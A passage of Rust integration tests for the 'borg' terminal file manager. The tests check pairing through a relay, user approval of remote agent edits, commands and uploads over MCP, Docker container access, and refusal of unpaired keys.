    app.wait_until("the command ran in the console the user sees", |s| {
        s.contains(" echo from-claude > made.txt") && s.contains("done-42")
    })?;
    Ok(())
}

#[test]
fn the_connect_dialog_copies_a_command_that_starts_claude_on_this_borg() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "agent-connect")?;
    app.send(keys::f(1))?;
    app.wait_text("C  Remote access to this borg")?;
    app.send("c")?;
    app.wait_text("Start Claude Code connected to this borg")?;
    app.wait_text("claude --mcp-config")?;
    // Without a relay, borg cloud says what is missing, and Enter copies nothing there.
    app.wait_text("No relay is set")?;
    app.send(keys::tab())?;
    app.send(keys::enter())?;
    app.wait_text("Copied; paste it into a terminal on your computer")?;
    Ok(())
}

#[test]
fn a_relay_typed_into_the_connect_dialog_is_saved_and_gives_a_pairing_link() -> Result<()> {
    let fixture = fixture()?;
    let relay = relay()?;
    let mut app = start(&fixture, "agent-relay")?;
    app.send(keys::f(1))?;
    app.wait_text("C  Remote access to this borg")?;
    app.send("c")?;
    app.wait_text("No relay is set")?;
    app.send(&relay)?;
    app.wait_text("Enter saves the relay")?;
    app.send(keys::enter())?;
    let shown = app.wait_until("the pairing link", |s| pairing_link(s).is_some())?;
    let link = pairing_link(&shown).unwrap();
    ensure!(link.starts_with(&format!("borg+{relay}/")), "{link}");
    let config = fs::read_to_string(fixture.config_file())?;
    ensure!(config.contains(&format!("relay = \"{relay}\"")), "the relay is saved: {config}");
    Ok(())
}

#[test]
fn f3_shows_the_pairing_command_alone_to_select_where_the_clipboard_does_not_work() -> Result<()> {
    let fixture = fixture()?;
    let relay = relay()?;
    fixture.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut app = start(&fixture, "agent-plain")?;
    app.send(keys::f(1))?;
    app.wait_text("C  Remote access to this borg")?;
    app.send("c")?;
    let shown = app.wait_until("the pairing link", |s| pairing_link(s).is_some())?;
    let link = pairing_link(&shown).unwrap();
    app.send(keys::f(3))?;
    let plain = app.wait_until("the command alone", |s| s.contains("Press any key to return to borg"))?;
    // The terminal wraps the command itself, so its rows join into the link again.
    let lines = plain.lines();
    let first = lines.iter().position(|line| line.starts_with("borg pair '")).context("the command is shown")?;
    let command: String =
        lines[first..].iter().take_while(|line| !line.is_empty()).map(|line| line.trim_end()).collect();
    ensure!(command == format!("borg pair '{link}'"), "{command}\n{}", lines.join("\n"));
    ensure!(!lines.iter().any(|line| line.contains('│')), "nothing of borg's screen: {}", lines.join("\n"));
    app.send("x")?;
    app.wait_text("Remote access")?;
    app.wait_text("Tab picks")?;
    Ok(())
}

#[test]
fn a_pairing_approval_shows_over_the_command_shown_plainly_and_the_connect_dialog_comes_back() -> Result<()> {
    let relay = relay()?;
    let fixture = fixture()?;
    fixture.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut app = Session::builder(BORG, &fixture).size(130, 34).label("pair-over-plain").spawn()?;
    app.wait_text(READY)?;
    let link = show_pairing_link(&mut app)?;
    app.send(keys::f(3))?;
    app.wait_text("Press any key to return to borg")?;
    pair_with_link(&mut app, &fixture, &link)?;
    app.wait_text("Tab picks")?;
    ensure!(!app.snapshot().contains("Press any key to return to borg"), "the plain command stays gone");
    Ok(())
}

#[test]
fn a_pairing_approval_closes_with_a_notice_once_borg_pair_stops_waiting() -> Result<()> {
    let relay = relay()?;
    let fixture = fixture()?;
    fixture.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut app = Session::builder(BORG, &fixture).size(130, 34).label("pair-withdrawn").spawn()?;
    app.wait_text(READY)?;
    let link = show_pairing_link(&mut app)?;
    let mut pairing = ask_to_pair(&mut app, &fixture.root().join("computer"), &link)?;
    pairing.kill()?;
    pairing.wait()?;
    app.wait_text("Remote stopped waiting for your answer")?;
    app.wait_gone("Pair this computer with borg?")?;
    app.wait_text("Tab picks")?;
    Ok(())
}

#[test]
fn an_agent_edits_container_files_and_works_in_a_container_shell_the_user_watches() -> Result<()> {
    let fixture = fixture()?;
    let bin = fake_docker(&fixture)?;
    fs::create_dir_all(bin.join("root/etc"))?;
    fs::write(bin.join("root/etc/app.conf"), "name = shop\nport = 80\n")?;
    let mut app = Session::builder(BORG, &fixture).path(&bin).size(130, 30).label("agent-docker").spawn()?;
    app.wait_text(READY)?;
    let mut mcp = Mcp::start_with_path(&fixture, &bin)?;
    mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18" }))?;
    let (_, containers) = mcp.call("read", serde_json::json!({ "source": "containers" }))?;
    ensure!(containers.contains("shop-web-1") && containers.contains("Running"), "{containers}");

    let (error, text) = mcp.call("read", serde_json::json!({ "path": "docker://web/etc/app.conf", "find": "port" }))?;
    ensure!(!error && text.contains("     2\tport = 80"), "{text}");
    let asking = std::thread::spawn(move || {
        let edited = mcp.call(
            "edit",
            serde_json::json!({ "path": "docker://web/etc/app.conf", "old": "port = 80", "new": "port = 8080" }),
        );
        (mcp, edited)
    });
    app.wait_text("Remote wants to edit")?;
    app.wait_text("/etc/app.conf in the shop-web-1 container")?;
    approve(&mut app)?;
    let (mut mcp, edited) = asking.join().unwrap();
    let (error, text) = edited?;
    ensure!(!error && text.contains("docker://shop-web-1/etc/app.conf"), "{text}");
    ensure!(fs::read_to_string(bin.join("root/etc/app.conf"))? == "name = shop\nport = 8080\n");

    let asking = std::thread::spawn(move || {
        let first =
            mcp.call("run", serde_json::json!({ "at": "docker://web", "command": "cd /tmp && echo in-$((6*7))" }));
        (mcp, first)
    });
    app.wait_text("cd /tmp && echo in-$((6*7))")?;
    approve(&mut app)?;
    let (mut mcp, first) = asking.join().unwrap();
    let (error, text) = first?;
    ensure!(!error && text == "exit 0\nin-42\n", "{text:?}");
    app.wait_until("the user watches it in the Docker view's shell", |s| {
        s.contains("Alt-2 Shell ●") && s.contains("in-42")
    })?;

    let asking = std::thread::spawn(move || {
        mcp.call("run", serde_json::json!({ "at": "docker://shop-web-1", "command": "pwd" }))
    });
    app.wait_text("Remote wants to run")?;
    approve(&mut app)?;
    let (error, text) = asking.join().unwrap()?;
    ensure!(!error && text.trim_end().ends_with("/tmp"), "the shell keeps its folder between commands: {text:?}");
    Ok(())
}

#[test]
fn option_left_and_right_move_by_words_on_the_command_line() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "word-moves")?;
    app.send("echo one two")?;
    app.wait_until("typed", |s| prompt(s).contains("echo one two"))?;
    // Option-Left and Option-Right as terminals send them: Esc b and Esc f.
    app.send("\x1bb")?;
    app.send("X")?;
    app.wait_until("the cursor moved a word left", |s| prompt(s).contains("echo one Xtwo"))?;
    app.send("\x1bb\x1bb\x1bf")?;
    app.send("Y")?;
    app.wait_until("and a word right", |s| prompt(s).contains("echo oneY Xtwo"))?;
    ensure!(!app.snapshot().contains("Collection"), "no collections panel opened");
    Ok(())
}

#[test]
fn a_typed_cd_moves_the_panel_and_the_picker_offers_folders_in_each_shell() -> Result<()> {
    for (shell, _) in Shell::available() {
        let fixture = fixture()?;
        fixture.dir("beta/two words")?;
        let mut app = start_with(&fixture, &format!("typed-cd-{}", shell.program()), shell)?;
        app.send("cd alpha")?;
        app.wait_until("typed", |s| prompt(s).contains("cd alpha"))?;
        let console = std::cell::Cell::new(false);
        app.send(keys::enter())?;
        app.wait_until(&format!("the panel follows {} into alpha", shell.program()), |s| {
            console.set(console.get() || s.contains("Borg console"));
            s.contains("one.txt") && prompt(s).trim() == "$"
        })?;
        ensure!(!console.get(), "{} showed the console for a cd", shell.program());

        app.send("cd ")?;
        app.wait_text("Enter Open")?;
        app.send(keys::up())?.send(keys::enter())?;
        app.wait_until(&format!("{} is back in the first folder with the line cleared", shell.program()), |s| {
            s.contains(READY) && prompt(s).trim() == "$"
        })?;

        app.send("ls beta/tw")?;
        app.wait_text("Enter Complete")?;
        app.send(keys::up())?.send(keys::enter())?;
        app.wait_until(&format!("{} takes the folder with its space escaped", shell.program()), |s| {
            prompt(s).contains("ls beta/two\\ words/")
        })?;
        app.send(keys::ctrl('u'))?;
    }
    Ok(())
}

#[test]
fn the_folder_picker_keeps_the_arrows_comes_back_after_esc_and_tab_fills_in_a_folder() -> Result<()> {
    const PICKER: &str = "Esc Hide";
    const SPACED: &str = "two words";
    for (shell, _) in Shell::available() {
        let fixture = fixture()?;
        fs::create_dir_all(fixture.home().join(SPACED).join("inner"))?;
        let mut app = start_with(&fixture, &format!("picker-keys-{}", shell.program()), shell)?;
        app.send("cd ~")?;
        app.wait_until("typed", |s| prompt(s).contains("cd ~"))?;
        app.send(keys::enter())?;
        app.wait_until(&format!("{} is home", shell.program()), |s| s.contains(SPACED) && prompt(s).trim() == "$")?;

        app.send("cd ")?;
        app.wait_text(PICKER)?;
        app.send(keys::esc())?;
        app.wait_gone(PICKER)?;
        app.send("tw")?;
        app.wait_text(PICKER)?;

        app.send(keys::down())?;
        let screen = app.settle()?;
        ensure!(screen.contains(PICKER), "{} closed the picker on Down", shell.program());
        ensure!(!highlighted(&screen, SPACED), "Down reached the panel in {}", shell.program());

        app.send(keys::up())?.send(keys::down())?.send(keys::tab())?;
        app.wait_until(&format!("{} has the folder filled in with its space escaped", shell.program()), |s| {
            prompt(s).contains("cd ~/two\\ words/") && s.contains("~/two words/inner")
        })?;
        app.send(keys::enter())?;
        app.wait_until(&format!("{} ran the cd that Tab filled in", shell.program()), |s| {
            s.contains("inner") && prompt(s).trim() == "$" && !s.contains(PICKER)
        })?;
    }
    Ok(())
}

/// What a paired computer keeps in its `link` folder: its key and the servers it paired with.
const COMPUTER_FILES: [&str; 3] = ["computer-key", "computer.json", "servers.json"];

/// The key a computer whose borg keeps its state in `computer` proves itself with.
fn computer_identity(computer: &Path) -> Result<borg_link::Identity> {
    let text = fs::read_to_string(computer.join("link/computer-key"))?;
    borg_link::Identity::from_text(text.lines().next().unwrap_or_default()).context("a computer key")
}

/// Runs a relay without TLS in this process, on a free port, for the test's lifetime.
fn relay() -> Result<String> {
    let listener = std::net::TcpListener::bind("127.0.0.1:0")?;
    let address = listener.local_addr()?;
    listener.set_nonblocking(true)?;
    std::thread::spawn(move || {
        let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build().expect("a runtime");
        runtime.block_on(async move {
            let listener = tokio::net::TcpListener::from_std(listener).expect("the listener");
            borg_relay::serve(listener, borg_relay::Options::default()).await;
        });
    });
    Ok(format!("ws://{address}"))
}

fn relay_with_idle_proxy(idle: std::time::Duration) -> Result<String> {
    let target = relay()?.trim_start_matches("ws://").to_owned();
    let listener = std::net::TcpListener::bind("127.0.0.1:0")?;
    let address = listener.local_addr()?;
    listener.set_nonblocking(true)?;
    std::thread::spawn(move || {
        let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build().expect("a runtime");
        runtime.block_on(async move {
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let listener = tokio::net::TcpListener::from_std(listener).expect("the proxy listener");
            while let Ok((client, _)) = listener.accept().await {
                let target = target.clone();
                tokio::spawn(async move {
                    let Ok(server) = tokio::net::TcpStream::connect(target).await else { return };
                    let (mut client_read, mut client_write) = client.into_split();
                    let (mut server_read, mut server_write) = server.into_split();
                    let mut outbound = [0; 64 * 1024];
                    let mut inbound = [0; 64 * 1024];
                    let mut active = tokio::time::Instant::now();
                    loop {
                        tokio::select! {
                            next = client_read.read(&mut outbound) => {
                                let Ok(count) = next else { break };
                                if count == 0 || server_write.write_all(&outbound[..count]).await.is_err() { break; }
                                active = tokio::time::Instant::now();
                            }
                            next = server_read.read(&mut inbound) => {
                                let Ok(count) = next else { break };
                                if count == 0 || client_write.write_all(&inbound[..count]).await.is_err() { break; }
                            }
                            () = tokio::time::sleep_until(active + idle) => break,
                        }
                    }
                });
            }
        });
    });
    Ok(format!("ws://{address}"))
}

#[derive(Default)]
struct ConnectionGate {
    paused: std::sync::atomic::AtomicBool,
    delay_ms: std::sync::atomic::AtomicU64,
    transit_ms: std::sync::atomic::AtomicU64,
}

fn relay_with_connection_gate() -> Result<(String, std::sync::Arc<ConnectionGate>)> {
    use std::sync::{Arc, atomic::Ordering};
    let target = relay()?.trim_start_matches("ws://").to_owned();
    let listener = std::net::TcpListener::bind("127.0.0.1:0")?;
    let address = listener.local_addr()?;
    listener.set_nonblocking(true)?;
    let paused = Arc::new(ConnectionGate::default());
    let gate = paused.clone();
    std::thread::spawn(move || {
        let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build().expect("a runtime");
        runtime.block_on(async move {
            use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
            /// Carries bytes one way and hands each on `transit_ms` after it was read, as a link
            /// with that latency would. Bytes read while others are in transit follow close behind
            /// them, so a frame that arrives in many reads lands `transit_ms` late as a whole.
            async fn forward(
                mut read: impl AsyncRead + Unpin,
                mut write: impl AsyncWrite + Unpin,
                gate: Arc<ConnectionGate>,
            ) -> std::io::Result<()> {
                const TRANSIT_BUFFER: usize = 16 * 1024;
                let (sender, mut receiver) = tokio::sync::mpsc::unbounded_channel();
                let carry = async move {
                    let mut bytes = [0; TRANSIT_BUFFER];
                    loop {
                        let count = read.read(&mut bytes).await?;
                        let transit = std::time::Duration::from_millis(gate.transit_ms.load(Ordering::SeqCst));
                        if sender.send((tokio::time::Instant::now() + transit, bytes[..count].to_vec())).is_err()
                            || count == 0
                        {
                            return Ok::<_, std::io::Error>(());
                        }
                    }
                };
                let land = async move {
                    while let Some((arrival, bytes)) = receiver.recv().await {
                        tokio::time::sleep_until(arrival).await;
                        if bytes.is_empty() {
                            return write.shutdown().await;
                        }
                        write.write_all(&bytes).await?;
                    }
                    Ok(())
                };
                tokio::try_join!(carry, land).map(|_| ())
            }
            let listener = tokio::net::TcpListener::from_std(listener).expect("the gated listener");
            while let Ok((client, _)) = listener.accept().await {
                let target = target.clone();
                let gate = gate.clone();
                tokio::spawn(async move {
                    tokio::time::sleep(std::time::Duration::from_millis(gate.delay_ms.load(Ordering::SeqCst))).await;
                    while gate.paused.load(Ordering::SeqCst) {
                        tokio::time::sleep(std::time::Duration::from_millis(25)).await;
                    }
                    if let Ok(server) = tokio::net::TcpStream::connect(target).await {
                        let _ = client.set_nodelay(true);
                        let _ = server.set_nodelay(true);
                        let (client_read, client_write) = client.into_split();
                        let (server_read, server_write) = server.into_split();
                        let _ = tokio::try_join!(
                            forward(client_read, server_write, gate.clone()),
                            forward(server_read, client_write, gate),
                        );
                    }
                });
            }
        });
    });
    Ok((format!("ws://{address}"), paused))
}

/// The pairing link in the Connect dialog: the dialog wraps it over rows that start at the
/// same column as the command.
fn pairing_link(snapshot: &Snapshot) -> Option<String> {
    const COMMAND: &str = "borg pair '";
    let lines: Vec<Vec<char>> = snapshot.lines().iter().map(|line| line.chars().collect()).collect();
    let (row, column) = lines.iter().enumerate().find_map(|(row, line)| {
        let text: String = line.iter().collect();
        text.find(COMMAND).map(|byte| (row, text[..byte].chars().count()))
    })?;
    let mut command = String::new();
    for line in &lines[row..] {
        let piece: String = line.iter().skip(column).take_while(|&&c| c != '│').collect();
        command.push_str(piece.trim_end());
        if command.len() > COMMAND.len() && command.ends_with('\'') {
            return Some(command[COMMAND.len()..command.len() - 1].to_owned());
        }
    }
    None
}

/// Pairs a computer, whose borg keeps its key in a folder of the fixture, with the borg in
/// `app` through the Connect dialog's link, approving it there: the computer's folder and the
/// name it knows the server by.
fn pair_computer(app: &mut Session, fixture: &Fixture) -> Result<(std::path::PathBuf, String)> {
    let link = show_pairing_link(app)?;
    app.send(keys::esc())?;
    pair_with_link(app, fixture, &link)
}

/// Opens the Connect dialog and waits for the pairing link it shows.
fn show_pairing_link(app: &mut Session) -> Result<String> {
    app.send(keys::f(1))?;
    app.wait_text("Remote access to this borg")?;
    app.send("c")?;
    let shown = app.wait_until("the pairing link", |s| pairing_link(s).is_some())?;
    let link = pairing_link(&shown).unwrap();
    ensure!(link.starts_with("borg+ws://127.0.0.1:"), "{link}");
    Ok(link)
}

/// Pairs a computer with the link, and approves the pairing in the server's borg once it asks,
/// without a key first.
fn pair_with_link(app: &mut Session, fixture: &Fixture, link: &str) -> Result<(std::path::PathBuf, String)> {
    let computer = fixture.root().join("computer");
    let pairing = ask_to_pair(app, &computer, link)?;
    let dialog = app.wait_until("the pairing code", |s| s.contains("shows this code"))?.lines().join("\n");
    approve(app)?;
    let paired = pairing.wait_with_output()?;
    let said = format!("{}{}", String::from_utf8_lossy(&paired.stdout), String::from_utf8_lossy(&paired.stderr));
    ensure!(paired.status.success() && said.contains("Paired with"), "{said}");
    // Both ends showed one code: the names `borg pair` printed are in the dialog, in order.
    let names: Vec<&str> = said
        .lines()
        .skip_while(|line| !line.starts_with("The pairing code is"))
        .skip(2)
        .take(2)
        .flat_map(|row| row.split(" · ").filter_map(|symbol| symbol.split_whitespace().last()))
        .collect();
    ensure!(names.len() == 6, "borg pair prints six symbols: {said}");
    let (_, mut rest) = dialog.split_once("Computer:").context("the dialog names the computer")?;
    rest = rest.split_once('\n').map_or("", |(_, after)| after);
    for name in &names {
        let at = rest.find(name).with_context(|| format!("{name} of {names:?} is not in the dialog:\n{dialog}"))?;
        rest = &rest[at + name.len()..];
    }
    let name =
        said.lines().find_map(|line| line.strip_prefix("Paired with ")).unwrap().trim_end_matches('.').to_owned();
    ensure!(said.contains(&format!("mcp remote {name}")), "it shows the line for Claude Code: {said}");

    Ok((computer, name))
}

/// Runs `borg pair` with the link on a computer whose borg keeps its state in `computer`, once
/// the server's borg is at its relay, and waits until the server's borg asks to pair.
fn ask_to_pair(app: &mut Session, computer: &Path, link: &str) -> Result<std::process::Child> {
    let target = borg_link::PairingLink::parse(link).expect("the dialog shows a valid pairing link");
    let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build()?;
    let registration_deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    loop {
        match runtime.block_on(borg_link::relay::dial(&target.relay, &target.server)) {
            Ok(socket) => {
                drop(socket);
                break;
            }
            Err(_) if std::time::Instant::now() < registration_deadline => {
                std::thread::sleep(std::time::Duration::from_millis(50));
            }
            Err(error) => {
                anyhow::bail!("the test server did not register at its relay: {error:#}\n{}", app.snapshot().text())
            }
        }
    }
    let mut pairing = std::process::Command::new(BORG)
        .args(["pair", link])
        .env("BORG_STATE_DIR", computer)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()?;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    loop {
        if app.snapshot().contains("Pair this computer with borg?") {
            break;
        }
        if let Some(status) = pairing.try_wait()? {
            let output = pairing.wait_with_output()?;
            anyhow::bail!(
                "borg pair exited {status} before asking for approval: {}{}",
                String::from_utf8_lossy(&output.stdout),
                String::from_utf8_lossy(&output.stderr)
            );
        }
        anyhow::ensure!(
            std::time::Instant::now() < deadline,
            "timed out waiting for pairing approval\n{}",
            app.snapshot().lines().join("\n")
        );
        app.pump(std::time::Duration::from_millis(100))?;
    }
    Ok(pairing)
}

/// `borg mcp remote NAME` on a computer whose borg keeps its key in `state`.
fn remote_mcp(state: &Path, name: &str) -> Result<Mcp> {
    let child = std::process::Command::new(BORG)
        .args(["mcp", "remote", name])
        .env("BORG_STATE_DIR", state)
        .env("HOME", state)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()?;
    let mut mcp = Mcp::talk(child);
    mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18" }))?;
    Ok(mcp)
}

#[test]
fn a_computer_pairs_through_borg_cloud_and_claude_works_there_end_to_end_encrypted() -> Result<()> {
    let relay = relay()?;
    let fixture = fixture()?;
    fixture.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut app = Session::builder(BORG, &fixture).size(130, 34).label("cloud").spawn()?;
    app.wait_text(READY)?;

    let (computer, name) = pair_computer(&mut app, &fixture)?;

    // Claude on the computer works in the borg on the server.
    let mut mcp = remote_mcp(&computer, &name)?;
    let tools = mcp.request("tools/list", serde_json::json!({}))?;
    let names: Vec<&str> = tools["tools"].as_array().unwrap().iter().filter_map(|t| t["name"].as_str()).collect();
    ensure!(names.contains(&"download") && names.contains(&"upload") && names.contains(&"run"), "{names:?}");
    let (error, screen) = mcp.call("screen", serde_json::json!({}))?;
    ensure!(!error && screen.contains("The user is looking at the panels"), "{screen}");
    let (_, notes) = mcp.call("read", serde_json::json!({ "path": "notes.txt" }))?;
    ensure!(notes.ends_with("     1\thello\n"), "{notes}");

    let (error, text) = mcp.call("download", serde_json::json!({ "path": "notes.txt" }))?;
    ensure!(!error && fs::read_to_string(computer.join("Downloads/notes.txt"))? == "hello\n", "{text}");
    let (error, text) = mcp.call("download", serde_json::json!({ "path": "notes.txt" }))?;
    ensure!(error && text.contains("already exists"), "{text}");
    let (error, text) =
        mcp.call("download", serde_json::json!({ "path": "notes.txt", "to": fixture.root().to_string_lossy() }))?;
    ensure!(error && text.contains("only inside"), "{text}");

    let big: Vec<u8> = (0..3_000_000u32).map(|n| (n % 253) as u8).collect();
    let local = fixture.root().join("big.bin");
    fs::write(&local, &big)?;
    let asking = std::thread::spawn(move || {
        let uploaded = mcp.call("upload", serde_json::json!({ "from": local.to_string_lossy(), "to": "big.bin" }));
        (mcp, uploaded)
    });
    app.wait_text("Remote wants to upload a file")?;
    app.wait_text("asked from")?;
    app.wait_text("Source: ")?;
    approve(&mut app)?;
    let (mut mcp, uploaded) = asking.join().unwrap();
    let (error, text) = uploaded?;
    ensure!(!error && fs::read(fixture.work().join("big.bin"))? == big, "{text}");

    let asking = std::thread::spawn(move || mcp.call("run", serde_json::json!({ "command": "echo remote-$((6*7))" })));
    app.wait_text("echo remote-$((6*7))")?;
    approve(&mut app)?;
    let (error, text) = asking.join().unwrap()?;
    ensure!(!error && text == "exit 0\nremote-42\n", "{text:?}");

    // Another computer, which knows the server but holds no paired key, is refused.
    let stranger = fixture.root().join("stranger");
    fs::create_dir_all(stranger.join("link"))?;
    fs::copy(computer.join("link/servers.json"), stranger.join("link/servers.json"))?;
    let mut intruder = remote_mcp(&stranger, &name)?;
    let (error, text) = intruder.call("screen", serde_json::json!({}))?;
    ensure!(error && text.contains("does not accept this computer's key"), "{text}");
    Ok(())
}

#[test]
fn reads_from_another_computer_wait_for_approval_when_the_user_asks_for_that() -> Result<()> {
    let relay = relay()?;
    let fixture = fixture()?;
    fixture
        .configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n[plugins]\nagent-ask-reads = true\n"))?;
    let mut app = Session::builder(BORG, &fixture).size(130, 34).label("cloud-reads").spawn()?;
    app.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut app, &fixture)?;
    let mut mcp = remote_mcp(&computer, &name)?;
    let asking = std::thread::spawn(move || {
        let read = mcp.call("read", serde_json::json!({ "path": "notes.txt" }));
        (mcp, read)
    });
    app.wait_text("Remote wants to read")?;
    decline(&mut app)?;
    let (mut mcp, read) = asking.join().unwrap();
    let (error, text) = read?;
    ensure!(error && text.contains("declined"), "{text}");
    let asking = std::thread::spawn(move || mcp.call("read", serde_json::json!({ "path": "notes.txt" })));
    app.wait_text("Remote wants to read")?;
    approve(&mut app)?;
    let (error, text) = asking.join().unwrap()?;
    ensure!(!error && text.ends_with("     1\thello\n"), "{text}");
    Ok(())
}

#[test]
fn remote_host_reports_its_version_and_streams_large_folders_without_duplicate_pages() -> Result<()> {
    let relay_url = relay()?;
    let fixture = fixture()?;
    fixture.configure(&format!("return-to-panels = false\nrelay = \"{relay_url}\"\n"))?;
    let mut app = Session::builder(BORG, &fixture).size(130, 34).label("remote-pages").spawn()?;
    app.wait_text(READY)?;
    let (computer, _) = pair_computer(&mut app, &fixture)?;
    let directory = fixture.work().join("large");
    fs::create_dir(&directory)?;
    for n in 0..2048 {
        fs::write(directory.join(format!("entry-{n}")), b"")?;
    }
    let servers: serde_json::Value = serde_json::from_slice(&fs::read(computer.join("link/servers.json"))?)?;
    let server = &servers[0];
    let relay = borg_link::Relay::parse(server["relay"].as_str().unwrap()).unwrap();
    let key = borg_link::unhex(server["key"].as_str().unwrap()).unwrap();
    let identity = computer_identity(&computer)?;
    let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build()?;
    runtime.block_on(async {
        let socket = borg_link::relay::dial(&relay, &key).await?;
        let mut channel =
            borg_link::initiate(socket, &identity, &key, br#"{"kind":"session"}"#, borg_link::Exchange::PostQuantum)
                .await?;
        let answer: serde_json::Value = serde_json::from_slice(&channel.recv().await?.context("hello")?)?;
        ensure!(answer["ok"] == true);
        async fn call(
            channel: &mut borg_link::Channel,
            tool: &str,
            args: serde_json::Value,
        ) -> Result<serde_json::Value> {
            channel.send(&serde_json::to_vec(&serde_json::json!({"tool":tool,"args":args}))?).await?;
            receive(channel).await
        }
        async fn receive(channel: &mut borg_link::Channel) -> Result<serde_json::Value> {
            let bytes =
                tokio::time::timeout(std::time::Duration::from_secs(10), channel.recv()).await??.context("reply")?;
            let reply: serde_json::Value = serde_json::from_slice(&bytes)?;
            ensure!(reply["ok"] == true, "{reply}");
            Ok(serde_json::from_str(reply["text"].as_str().unwrap())?)
        }
        let host = call(&mut channel, "host_info", serde_json::json!({})).await?;
        ensure!(host["version"] == env!("CARGO_PKG_VERSION"));
        ensure!(host["os"] == std::env::consts::OS && host["service"] == false);
        ensure!(host["sessions"].as_array().is_some_and(|sessions| !sessions.is_empty()));
        let mut cursor = serde_json::Value::Null;
        let mut names = std::collections::HashSet::new();
        let mut chunks = 0;
        loop {
            let page = call(
                &mut channel,
                "fs_list",
                serde_json::json!({
                    "session":"default", "path":directory, "stream":true, "cursor":cursor, "limit":128
                }),
            )
            .await?;
            ensure!(page["streaming"] == true);
            let entries = page["entries"].as_array().context("entries")?;
            ensure!(entries.len() <= 128);
            for entry in entries {
                ensure!(names.insert(entry["name"].as_str().unwrap().to_owned()), "duplicate entry");
            }
            chunks += 1;
            cursor = page["cursor"].clone();
            if cursor.is_null() {
                break;
            }
        }
        ensure!(names.len() == 2048 && chunks >= 16, "{} entries, {chunks} chunks", names.len());
        names.clear();
        let mut page = call(
            &mut channel,
            "fs_list",
            serde_json::json!({
                "session":"default", "path":directory, "stream":true, "push":true, "limit":128
            }),
        )
        .await?;
        let mut chunks = 0;
        loop {
            ensure!(page["pushed"] == true);
            let entries = page["entries"].as_array().context("pushed entries")?;
            ensure!(entries.len() <= if chunks == 0 { 128 } else { 512 });
            for entry in entries {
                ensure!(names.insert(entry["name"].as_str().unwrap().to_owned()), "duplicate pushed entry");
            }
            chunks += 1;
            if page["cursor"].is_null() {
                break;
            }
            // No new client request: the host sends the remaining chunks over this stream.
            page = receive(&mut channel).await?;
        }
        ensure!(names.len() == 2048 && chunks > 1);
        Ok::<_, anyhow::Error>(())
    })?;
    Ok(())
}

/// The hosts overview asks a paired host for its figures over borg cloud, shows its card, and
/// remembers when the host last answered once the page closes.
#[test]
fn the_hosts_overview_shows_a_card_with_the_hosts_figures() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("overview-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(120, 32).label("overview-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send("o")?;
    local.wait_text("1 of 1 answering")?;
    local.wait_until("the host's figures on its card", |screen| {
        screen.contains(&name) && screen.contains("CPU") && screen.contains("RAM") && screen.contains("Up ")
    })?;
    // The page reads the host over a monitor connection, which the host counts as no client.
    let paired: serde_json::Value = serde_json::from_slice(&fs::read(host.state().join("link/computers.json"))?)?;
    let client_name = paired[0]["name"].as_str().context("paired client name")?;
    remote.send(keys::alt(KeyCode::Char('h')))?;
    remote.wait_text(&format!("Client {client_name} · Not connected"))?;
    remote.wait_text("Connections: 0")?;
    remote.send(keys::esc())?;
    local.send(keys::esc())?;
    local.wait_gone("1 of 1 answering")?;
    local.wait_until("the time the host last answered saved", |_| {
        fs::read_to_string(client.state().join("hosts-seen.json")).is_ok_and(|seen| seen.contains("\": "))
    })?;
    Ok(())
}

/// An agent connected to `borg mcp` on the computer reads how every paired host is doing, with
/// the target IDs the other tools take, as text and as data.
#[test]
fn an_agent_reads_every_paired_host_through_borg_mcp() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("agent-hosts-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    // Its own runtime folder, so `borg mcp` finds no borg session to work in but the hosts.
    let elsewhere = fixture()?;
    let child = std::process::Command::new(BORG)
        .arg("mcp")
        .env("BORG_STATE_DIR", &computer)
        .env("HOME", &computer)
        .env("XDG_RUNTIME_DIR", elsewhere.runtime())
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()?;
    let mut mcp = Mcp::talk(child);
    mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18" }))?;
    let tools = mcp.request("tools/list", serde_json::json!({}))?;
    ensure!(tools.to_string().contains("\"hosts\""), "{tools}");

    let result = mcp.request("tools/call", serde_json::json!({ "name": "hosts", "arguments": {} }))?;
    let text = result["content"][0]["text"].as_str().unwrap_or_default();
